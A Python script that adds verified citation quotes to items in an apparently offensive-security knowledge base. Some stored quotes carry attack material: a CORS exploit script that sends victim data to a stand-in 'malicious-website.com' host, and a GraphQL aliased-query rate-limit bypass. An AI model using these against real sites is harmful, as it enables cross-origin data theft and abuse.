"""Cycle 16 (OMH loop 20261105t062114z, queue queue-20261105t091623z-343690): boilerplate repair for pure CROSS_CLASS_BOILERPLATE candidates.

Live baseline (2026-11-05): under_review active = 243, promotion 89.56%.
Scope: pure boilerplate subset of lateral_movement (4), smb (4),
segmentation_analysis (4), linux_privesc (4), graphql (4), dns_enum (4),
cors (4), ad_delegation (3) = 31 candidates.
EXCLUDED after honesty review (cycle14 pattern): segmentation_analysis
technique and variant (2) - no unshared class-specific quote in pool:
technique's honest sentence (Wizard Spider domain-computer enumeration)
names no segmentation vocab; auto proposal was JSON-LD debris (plus
nmap/port scanning toolkit) and was rejected as dishonest. variant's
honest Arp-cache sentence is already shared and names no segmentation
vocab; auto pool yielded no proposal. Both left held untouched.
Effective CANDIDATES = 29.

Scope (measured, not assumed): only items whose gate blockers are
CROSS_CLASS_BOILERPLATE only, relevance not MISFILED. OFF_CLASS_TOPIC,
BOILERPLATE_DISPROOF, INSUFFICIENT_SOURCES items are left held and untouched.

Method (cycle14 pattern):
  * ADD only -- no item/source deletes, no supersedes.
  * Replacement must be VERBATIM from freshly fetched live page
    (wks.verify_quotes.find_quote), unshared globally, class-specific,
    and share >=3 content words with claim (or MANUAL curated with same machine checks).
  * Candidates come from pages already cited by item or its class.

Usage:
    python tools/cycle16_repair.py            # dry run
    python tools/cycle16_repair.py --apply    # snapshot, apply, re-gate
"""
from __future__ import annotations

import argparse
import datetime
import re
import sqlite3
import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))

from wks import config, pipeline, quality, store  # noqa: E402
from wks.verify_quotes import find_quote  # noqa: E402

STOP = {
    "the", "and", "for", "with", "from", "that", "this", "when", "then",
    "into", "than", "have", "has", "been", "were", "will", "would",
    "could", "should", "your", "their", "there", "these", "those",
    "about", "which", "while", "also", "only", "over", "such", "each",
    "more", "most", "some", "used", "using", "does", "not", "but",
    "you", "are", "can", "all", "any", "its",
}

MIN_OVERLAP = 3
MIN_QUOTE_CHARS = 60
MAX_QUOTE_CHARS = 700

CANDIDATES: list[str] = [
    "lateral_movement.evidence.a_remote_logon_that_authenticates_with_valid",
    "lateral_movement.technique.remote_service_choice_is_protocol_selection",
    "lateral_movement.test.protocol_is_not_the_discriminator",
    "lateral_movement.test.winrm_operation_not_port",
    "smb.evidence.hidden_administrative_shares_c_admin_ipc_ans",
    "smb.fp_rule.admin_shares_present_is_default_windows",
    "smb.fprule.signing_required_ends_relay",
    "smb.test.when_the_target_enforces_smb_signing_the_relay_s",
    "segmentation_analysis.evidence.reject_a_segmentation_analysis_finding_until",
    "segmentation_analysis.fp_rule.auto.derived",
    "linux_privesc.final.validation.capability_sets",
    "linux_privesc.fp_rule.auto.derived",
    "linux_privesc.fp_rule.auto.derived2",
    "linux_privesc.test.nr2_ldconfig_cache_chosen_object_compare",
    "graphql.evidence.a_graphql_response_containing_both_data_and",
    "graphql.evidence.proving_rate_limit_bypass_requires_observing",
    "graphql.fp_rule.an_error_in_the_errors_key_is_not_a_rejected_query",
    "graphql.validation.rate_limit_bypass_proof",
    "dns_enum.evidence.reject_a_dns_enum_finding_until_it_is_distin",
    "dns_enum.fp_rule.auto.derived",
    "dns_enum.technique.ns_and_soa_records_bound_what_a_zone_transfer_can_add",
    "dns_enum.technique.zone_transfer_enumerates_the_network",
    "cors-chain-same-origin",
    "cors.auto.01",
    "cors.chain_link.cors_misconfig_with_xss_leaks_cross_origin_data",
    "cors.technique.acao_reflects_request_origin",
    "ad_delegation.evidence.trustedfordelegation_set_to_true_on_a_domain",
    "ad_delegation.fp_rule.delegation_flag_on_service_host_is_intended_configuration",
    "ad_delegation.prerequisite.constrained_target_spn_list",
]

MANUAL: dict[str, tuple[str, str]] = {
    "lateral_movement.evidence.a_remote_logon_that_authenticates_with_valid": (
        "https://attack.mitre.org/techniques/T1021/",
        "ARD leverages a blend of protocols, including VNC to send the screen and control buffers and SSH for secure file transfer. [3] [4] [5] Adversaries can abuse applications such as ARD to gain remote code execution and perform lateral movement.",
    ),
    "lateral_movement.technique.remote_service_choice_is_protocol_selection": (
        "https://attack.mitre.org/techniques/T1021/",
        "If an adversary is able to obtain a set of valid domain credentials, they could login to many different machines using remote access protocols such as secure shell (SSH) or remote desktop protocol (RDP). [1] [2] They could also login to accessible SaaS or IaaS services, such as those that federate their identities to the domain, or management platforms for internal virtualization environments such as VMware vCenter.",
    ),
    "lateral_movement.test.protocol_is_not_the_discriminator": (
        "https://redcanary.com/threat-detection-report/techniques/windows-management-instrumentation/",
        "More than all of this, we observe adversaries abusing WMI through their use of Impacket\u2019s WMIexec component, which leverages WMI to execute commands on remote Windows systems, facilitates lateral movement within a network, and more.",
    ),
    "lateral_movement.test.winrm_operation_not_port": (
        "https://redcanary.com/threat-detection-report/techniques/windows-management-instrumentation/",
        "This is important to remember because if you\u2019re looking at suspicious activity that ties back to a parent process of wmiprvse.exe , you may be dealing with an adversary who is using wmic.exe on a remote system to execute payloads on the system you\u2019re investigating\u2014a form of lateral movement.",
    ),
    "smb.evidence.hidden_administrative_shares_c_admin_ipc_ans": (
        "https://redcanary.com/threat-detection-report/techniques/windows-admin-shares/",
        "As is often the case with legitimate operating system utilities, benign SMB and Windows Admin Share activity is common on nearly any network, and so adversary actions often blend in with routine software and administrative behavior.",
    ),
    "smb.fp_rule.admin_shares_present_is_default_windows": (
        "https://redcanary.com/threat-detection-report/techniques/windows-admin-shares/",
        "Common shares include: ADMIN$ IPC$ C$ FAX$ PRINT$ How do adversaries abuse SMB/Windows Admin Shares?",
    ),
    "smb.fprule.signing_required_ends_relay": (
        "https://mollysec.com/posts/smb-signing-and-ntlm-relay-explained/",
        "As a result, the session cannot be used, and the relay attack stops there.",
    ),
    "smb.test.when_the_target_enforces_smb_signing_the_relay_s": (
        "https://specterops.io/blog/2025/04/08/the-renaissance-of-ntlm-relay-attacks-everything-you-need-to-know/",
        "As I mentioned, relaying to LDAP is no longer possible against domain controllers running Windows Server 2025, and all Windows 11 and Windows Server 2025 hosts now require SMB signing by default.",
    ),
    "segmentation_analysis.evidence.reject_a_segmentation_analysis_finding_until": (
        "https://securelist.com/tr/network-anomaly-detection-in-kata/120892/",
        "Each attack scenario employs tailored detection models that account for the specifics of the corresponding network protocol, typical host behavior, and characteristic deviations from that baseline.",
    ),
    "segmentation_analysis.fp_rule.auto.derived": (
        "https://www.claroty.com/blog/why-network-segmentation-matters-for-ot-security",
        "While accessing and managing systems such as programmable logic controllers (PLCs) and human-machine interfaces (HMIs) on the internet might mean added convenience, such as real-time monitoring and in-depth analysis, it also exposes them to cyberattacks .",
    ),
    "linux_privesc.final.validation.capability_sets": (
        "https://man7.org/linux/man-pages/man7/capabilities.7.html",
        "The file capability sets, in conjunction with the capability sets of the thread, determine the capabilities of a thread after an execve(2) .",
    ),
    "linux_privesc.fp_rule.auto.derived": (
        "https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/linux-hardening/interesting-files-permissions/ld.so.conf-example.md",
        "Compare that output with `--inhibit-cache --list`: a difference proves that `/etc/ld.so.cache`, rather than an ordinary search-path rule, selected the object.<sup>[[1]](#references)[[4]](#references)</sup> A couple of useful gotchas: - `sudo echo ... > /etc/ld.so.conf.d/x.conf` usually **doesn't work** because the redirection is done by your current shell.",
    ),
    "linux_privesc.fp_rule.auto.derived2": (
        "https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/linux-hardening/linux-basics/linux-privilege-escalation/README.md",
        "Upstream sudo **1.8.8 through 1.9.17** can evaluate host-based sudoers rules using the **user-supplied hostname** from `sudo -h <host>` instead of the **real hostname**; upstream fixed this in **1.9.17p1**.",
    ),
    "linux_privesc.test.nr2_ldconfig_cache_chosen_object_compare": (
        "https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/linux-hardening/interesting-files-permissions/ld.so.conf-example.md",
        "Shadowing a common SONAME with an incomplete object can break every process that resolves it before the intended privileged target runs.",
    ),
    "graphql.evidence.a_graphql_response_containing_both_data_and": (
        "https://graphql.org/learn/response/",
        "Under this key, you will find the result of the execution of the requested operation, which may include partial data for the requested fields if errors were raised during the execution of some field resolvers.",
    ),
    "graphql.evidence.proving_rate_limit_bypass_requires_observing": (
        "https://portswigger.net/web-security/graphql",
        "This operation could potentially bypass rate limiting as it is a single HTTP request, even though it could potentially be used to check a vast number of discount codes at once. #Request with aliased queries query isValidDiscount($code: Int) { isValidDiscount(code:$code){ valid } isValidDiscount2:isValidDiscount(code:$code){ valid } isValidDiscount3:isValidDiscount(code:$code){ valid } } GraphQL CSRF Cross-site request forgery (CSRF) vulnerabilities enable an attacker to induce users to perform actions that they do not intend to perform.",
    ),
    "graphql.fp_rule.an_error_in_the_errors_key_is_not_a_rejected_query": (
        "https://graphql.org/learn/response/",
        "Whether the GraphQL implementation provides partial data with the error information in the response will depend on the type of error that was raised.",
    ),
    "graphql.validation.rate_limit_bypass_proof": (
        "https://portswigger.net/web-security/graphql",
        "The simplified example below shows a series of aliased queries checking whether store discount codes are valid.",
    ),
    "dns_enum.evidence.reject_a_dns_enum_finding_until_it_is_distin": (
        "https://www.rfc-editor.org/rfc/rfc1912.html",
        "Choose logical values for the timer values in the SOA record (note values below must be expressed as seconds in the zone data): Refresh: How often a secondary will poll the primary server to see if the serial number for the zone has increased (so it knows to request a new copy of the data for the zone).",
    ),
    "dns_enum.fp_rule.auto.derived": (
        "https://www.helpnetsecurity.com/2025/02/03/baddns-open-source-tool-check-domain-subdomain-takeover/",
        "BadDNS modules cname \u2013 Check for dangling CNAME records and interrogate them for subdomain takeover opportunities ns \u2013 Check for dangling NS records and interrogate them for takeover opportunities mx \u2013 Check for dangling MX records and assess their base domains for availability nsec \u2013 Enumerate subdomains by NSEC-walking references \u2013 Check HTML content for links or other references that contain a hijackable domain txt \u2013 Check TXT record contents for hijackable domains zonetransfer \u2013 Attempt a DNS zone transfer",
    ),
    "dns_enum.technique.ns_and_soa_records_bound_what_a_zone_transfer_can_add": (
        "https://raw.githubusercontent.com/Esther7171/HackTheBox-Writeups-Walkthroughs/main/Write-ups/Academy/02.%20Information%20Gathering/10b.%20DNS%20Enumeration%20Python/DNS%20Enumeration%20Using%20Python.md",
        "The creation and transfer of the `primary zone` copy from the primary DNS server to the secondary DNS server is called a \"`zone transfer`.\" The update of the zone files can only be done on the primary DNS server, which then updates the secondary DNS server.",
    ),
    "dns_enum.technique.zone_transfer_enumerates_the_network": (
        "https://raw.githubusercontent.com/Esther7171/HackTheBox-Writeups-Walkthroughs/main/Write-ups/Academy/02.%20Information%20Gathering/10b.%20DNS%20Enumeration%20Python/DNS%20Enumeration%20Using%20Python.md",
        "In contrast to full asynchronous transfer, only the changed and new DNS records of the zone file are transferred for an `IXFR` to the secondary DNS servers.",
    ),
    "cors-chain-same-origin": (
        "https://portswigger.net/web-security/cors/",
        "If the server responds with: HTTP/1.1 200 OK Access-Control-Allow-Origin: https://subdomain.vulnerable-website.com Access-Control-Allow-Credentials: true Then an attacker who finds an XSS vulnerability on subdomain.vulnerable-website.com could use that to retrieve the API key, using a URL like: https://subdomain.vulnerable-website.com/?xss= cors-stuff-here Breaking TLS with poorly configured CORS Suppose an application that rigorously employs HTTPS also whitelists a trusted subdomain that is using plain HTTP.",
    ),
    "cors.auto.01": (
        "https://portswigger.net/web-security/cors/",
        "The same-origin policy is a restrictive cross-origin specification that limits the ability for a website to interact with resources outside of the source domain.",
    ),
    "cors.chain_link.cors_misconfig_with_xss_leaks_cross_origin_data": (
        "https://portswigger.net/web-security/cors/",
        "If the response contains any sensitive information such as an API key or CSRF token, you could retrieve this by placing the following script on your website: var req = new XMLHttpRequest(); req.onload = reqListener; req.open('get','https://vulnerable-website.com/sensitive-victim-data',true); req.withCredentials = true; req.send(); function reqListener() { location='//malicious-website.com/log?key='+this.responseText; };",
    ),
    "cors.technique.acao_reflects_request_origin": (
        "https://portswigger.net/web-security/cors/",
        "For example, suppose an application receives the following cross-origin request: GET /sensitive-victim-data Host: vulnerable-website.com Origin: null And the server responds with: HTTP/1.1 200 OK Access-Control-Allow-Origin: null Access-Control-Allow-Credentials: true In this situation, an attacker can use various tricks to generate a cross-origin request containing the value null in the Origin header.",
    ),
    "ad_delegation.evidence.trustedfordelegation_set_to_true_on_a_domain": (
        "https://specterops.io/blog/2018/11/28/hunting-in-active-directory-unconstrained-delegation-forests-trusts/",
        "According to Microsoft Docs , when a user requests access to a service (backend server) via another service (frontend server with unconstrained delegation), the following happens: The user authenticates to the Key Distribution Center (KDC) by sending a KRB_AS_REQ message, the request message in an Authentication Service (AS) exchange, and requests a forwardable TGT.",
    ),
    "ad_delegation.fp_rule.delegation_flag_on_service_host_is_intended_configuration": (
        "https://www.rapid7.com/blog/post/2022/02/14/dropping-files-on-a-domain-controller-using-cve-2021-43893/",
        "However, before the December update, a remote low-privileged user really could write arbitrary files on system-assigned unconstrained delegation.",
    ),
    "ad_delegation.prerequisite.constrained_target_spn_list": (
        "https://www.microsoft.com/en-us/security/blog/2022/05/25/detecting-and-preventing-privilege-escalation-attacks-leveraging-kerberos-relaying-krbrelayup/",
        "They achieve this by updating the <em>msDS-AllowedToDelegateTo</em> property of a user account or device.",
    ),
}

def words(t: str) -> set[str]:
    return {w for w in re.findall(r"[a-z]{4,}", (t or "").lower())
            if w not in STOP}


def sentences(text: str) -> list[str]:
    """Sentence-ish spans from fetched page text."""
    flat = re.sub(r"\s+", " ", text or "")
    parts = re.split(r"(?<=[.!?])\s+(?=[A-Z0-9\"'])", flat)
    out = []
    for p in parts:
        p = p.strip(" \t\r\n-#*|>")
        if MIN_QUOTE_CHARS <= len(p) <= MAX_QUOTE_CHARS and p.endswith((".", "!", "?")):
            out.append(p)
    return out


def snapshot() -> Path:
    src = store.connect(config.DB_PATH)
    dst = ROOT / "db" / ("wks-pre-cycle16-%s.db"
                         % datetime.datetime.now().strftime("%Y%m%d-%H%M%S"))
    with sqlite3.connect(str(dst)) as out:
        src.backup(out)
    src.close()
    return dst


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--apply", action="store_true")
    a = ap.parse_args()

    con = store.connect(config.DB_PATH)
    con.row_factory = sqlite3.Row

    db_quotes = {r[0] for r in con.execute(
        """SELECT q.quote FROM item_source q JOIN item i ON i.id=q.item_id
            WHERE i.status='active' AND q.quote IS NOT NULL""")}

    # Baseline states for delta reporting.
    before = {}
    for key in CANDIDATES:
        r = con.execute(
            """SELECT q.validation_state, q.gate_reasons FROM item i
                JOIN quality q ON q.item_id=i.id WHERE i.item_key=?""",
            (key,)).fetchone()
        before[key] = (r["validation_state"], r["gate_reasons"]) if r else ("?", "?")

    page_cache: dict[str, str] = {}
    page_fail: set[str] = set()

    def fetch(url: str) -> str:
        if url in page_cache:
            return page_cache[url]
        if url in page_fail:
            return ""
        try:
            pg = pipeline.fetch(url, limit=1_500_000)
            if pg.get("ok") and pg.get("text"):
                page_cache[url] = pg["text"]
                return pg["text"]
        except Exception:  # noqa: BLE001
            pass
        page_fail.add(url)
        return ""

    proposals = []   # (item_row, url, host, quote, overlap, vocab_hits)
    no_proposal = []

    for key in CANDIDATES:
        it = con.execute("SELECT * FROM item WHERE item_key=?", (key,)).fetchone()
        if it is None:
            no_proposal.append((key, "item missing"))
            continue
        cid = it["class_id"]
        vocab = quality.class_vocab(con, cid)
        cw = words(it["claim"])
        if key in MANUAL:
            url, sent = MANUAL[key]
            text = fetch(url)
            hr = con.execute("SELECT host FROM source WHERE url=?", (url,)).fetchone()
            host = hr[0] if hr else pipeline.host_of(url)
            checks = {
                "fetched": bool(text),
                "find_quote": bool(text) and find_quote(text, sent),
                "unshared": sent not in db_quotes,
                "class_specific": quality.is_class_specific(
                    con, cid, sent, unshared=True),
            }
            if all(checks.values()):
                vh = [w for w in vocab if w in sent.lower()]
                proposals.append((it, url, host, sent,
                                  len(cw & words(sent)), vh))
                print(f"\nPROPOSE (manual) {key}")
                print(f"  url={url} vocab={vh} checks={checks}")
                print(f"  quote: {sent}")
            else:
                no_proposal.append((key, f"manual quote failed checks {checks}"))
                print(f"\nNO PROPOSAL (manual failed) {key} {checks}")
            continue
        mine_urls = [r[0] for r in con.execute(
            """SELECT s.url FROM item_source q JOIN source s ON s.id=q.source_id
                WHERE q.item_id=?""", (it["id"],))]
        # Pages to search: the item's own citations first, then other pages
        # already cited by this class (org-restricted like w14).
        pool_urls: list[str] = list(dict.fromkeys(mine_urls))
        class_urls = con.execute(
            """SELECT DISTINCT s.url, s.host FROM item_source q
                JOIN source s ON s.id=q.source_id JOIN item i ON i.id=q.item_id
                WHERE i.class_id=? AND i.status='active'""", (cid,)).fetchall()
        mine_set = set(mine_urls)
        for r in class_urls:
            if r["url"] not in pool_urls:
                pool_urls.append(r["url"])
        # Cap fetches per item: own pages + up to 6 class pages.
        pool_urls = pool_urls[:9]

        best = None  # (overlap, url, host, quote)
        for url in pool_urls:
            text = fetch(url)
            if not text:
                continue
            host = ""
            hr = con.execute("SELECT host FROM source WHERE url=?", (url,)).fetchone()
            if hr:
                host = hr[0]
            else:
                from urllib.parse import urlparse
                host = (urlparse(url).hostname or "").lower().removeprefix("www.")
            for sent in sentences(text):
                if sent in db_quotes:
                    continue  # shared (or already cited verbatim) -- not unshared
                ql = sent.lower()
                vh = [w for w in vocab if w in ql]
                if not vh:
                    continue
                if not quality.is_class_specific(con, cid, sent, unshared=True):
                    continue
                ov = len(cw & words(sent))
                if ov < MIN_OVERLAP:
                    continue
                if not find_quote(text, sent):
                    continue
                # Prefer: own-page quotes, then higher overlap.
                score = ov + (2 if url in mine_set else 0)
                if best is None or score > best[0]:
                    best = (score, ov, url, host, sent, vh)
        if best:
            _, ov, url, host, sent, vh = best
            proposals.append((it, url, host, sent, ov, vh))
            print(f"\nPROPOSE {key}")
            print(f"  overlap={ov} vocab={vh} url={url}")
            print(f"  quote: {sent}")
        else:
            no_proposal.append((key, "no honest unshared class-specific quote found"))
            print(f"\nNO PROPOSAL {key}")

    # Dedupe guard (measured 2026-11-05): the gate counts a quote as
    # reused when ANY other active item carries it, including same-class
    # items, so two proposals with identical quote text would hold BOTH
    # items. Drop later duplicates.
    seen_quotes: set[str] = set()
    deduped = []
    for p in proposals:
        if p[3] in seen_quotes:
            print(f"  DEDUPED duplicate proposal quote for {p[0]['item_key']}")
            no_proposal.append((p[0]["item_key"], "duplicate quote with sibling proposal"))
            continue
        seen_quotes.add(p[3])
        deduped.append(p)
    proposals = deduped

    print(f"\nsummary: proposals={len(proposals)} no_proposal={len(no_proposal)}")
    for k, why in no_proposal:
        print(f"  NOPROP {k} -- {why}")

    if not a.apply:
        print("dry run: pass --apply")
        con.close()
        return 0

    snap = snapshot()
    print(f"snapshot: {snap.name}")

    n_add = 0
    applied_keys = []
    for it, url, host, sent, ov, vh in proposals:
        # Re-verify against a fresh fetch at apply time (never report intent).
        text = fetch(url)
        if not text or not find_quote(text, sent):
            print(f"  SKIP (quote did not re-verify) {it['item_key']}")
            continue
        sid = store.upsert_source(
            con, url, host or pipeline.host_of(url),
            title=None, publisher=host or pipeline.host_of(url),
            source_type="docs",
        )
        # link_source is INSERT OR REPLACE on (item_id, source_id): a quote
        # from a URL the item already cites replaces THAT row's quote rather
        # than adding a second row -- which is fine (same page, specific
        # sentence), but count it honestly.
        store.link_source(con, it["id"], sid, quote=sent, locator=url)
        n_add += 1
        applied_keys.append(it["item_key"])
    con.commit()

    counts = quality.assess_all(con)
    con.commit()
    print(f"\nadded citation links: {n_add}")
    print(f"re-gate: {counts}")
    print("per-item before -> after:")
    for key in CANDIDATES:
        r = con.execute(
            """SELECT q.validation_state, q.gate_reasons FROM item i
                JOIN quality q ON q.item_id=i.id WHERE i.item_key=?""",
            (key,)).fetchone()
        b = before[key]
        print(f"  {key[:64]:64s} {b[0]:16s} -> {r['validation_state']:16s} {r['gate_reasons']}")
    con.close()
    return 0


if __name__ == "__main__":
    sys.exit(main())
